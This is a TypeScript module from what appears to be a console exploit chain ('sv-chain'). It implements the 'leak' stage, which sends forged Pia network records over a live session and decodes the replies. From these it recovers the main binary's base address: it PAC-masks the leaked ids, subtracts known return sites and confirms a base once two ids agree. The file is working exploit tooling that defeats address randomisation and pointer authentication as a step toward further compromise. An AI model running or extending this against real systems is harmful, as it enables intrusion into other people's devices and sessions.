/**
 * `sv-chain leak` — bug 1 (the port-2 type-6 base leak), non-destructive.
 *
 * Two decoders run over the same replies and both are reported:
 *
 *   - `confirmMainBase` is the rule the live chain actually uses: PAC-mask
 *     each leaked id, subtract every known return site, keep page-aligned
 *     differences, and confirm the base two or more ids agree on. This is
 *     what decides `ok`.
 *   - `mainBaseFromLeak` is an older oracle, kept for
 *     its offline vectors. It adds a saved-x29 check and a base range that the
 *     console does not satisfy, so it reports "frame pointer" even on a capture
 *     whose base is right. Its output is carried along for comparison, never
 *     used as the verdict.
 */
import { confirmMainBase, mainBaseFromLeak, type ConfirmedBase, type LeakResult, type Type9Entry } from "../entry/index.ts";

/** Send the forged type-6/type-3 Pia records over a live seat and return the decoded type-9 replies. */
export interface LeakSession {
  exchangeLeakRecords(): Promise<readonly Type9Entry[]>;
}

export interface RunLeakOptions {
  /** A live, already-seated session. */
  readonly session?: LeakSession;
  /** Decode an already-captured reply set instead (offline testing, or replaying a capture). */
  readonly entries?: readonly Type9Entry[];
}

export interface LeakReport {
  /** True when the live rule confirmed a base: two or more ids agreed on it. */
  readonly ok: boolean;
  readonly mainBase: bigint | null;
  /** How many leaked ids backed `mainBase`. */
  readonly agreeing: number;
  /** Which return sites produced it, for the trace. */
  readonly sites: readonly string[];
  /** Page-aligned bases that lost; more than one is a sign of a noisy capture. */
  readonly rivals: readonly bigint[];
  readonly replies: number;
  /** What the stricter offline oracle made of the same replies. */
  readonly strict: LeakResult;
}

function report(entries: readonly Type9Entry[]): LeakReport {
  const confirmed: ConfirmedBase = confirmMainBase(entries);
  const sites = confirmed.mainBase === null
    ? []
    : [
        ...new Set(
          confirmed.candidates
            .filter((c) => c.base === confirmed.mainBase)
            .map((c) => `0x${c.site.toString(16)} (${c.label})`),
        ),
      ];
  return {
    ok: confirmed.confirmed,
    mainBase: confirmed.mainBase,
    agreeing: confirmed.agreeing,
    sites,
    rivals: confirmed.rivals,
    replies: entries.length,
    strict: mainBaseFromLeak(entries),
  };
}

export async function runLeak(options: RunLeakOptions = {}): Promise<LeakReport> {
  if (options.entries) return report(options.entries);
  if (options.session) return report(await options.session.exchangeLeakRecords());
  throw new Error("sv-chain leak needs either a live session or --input <captured-entries.json>.");
}
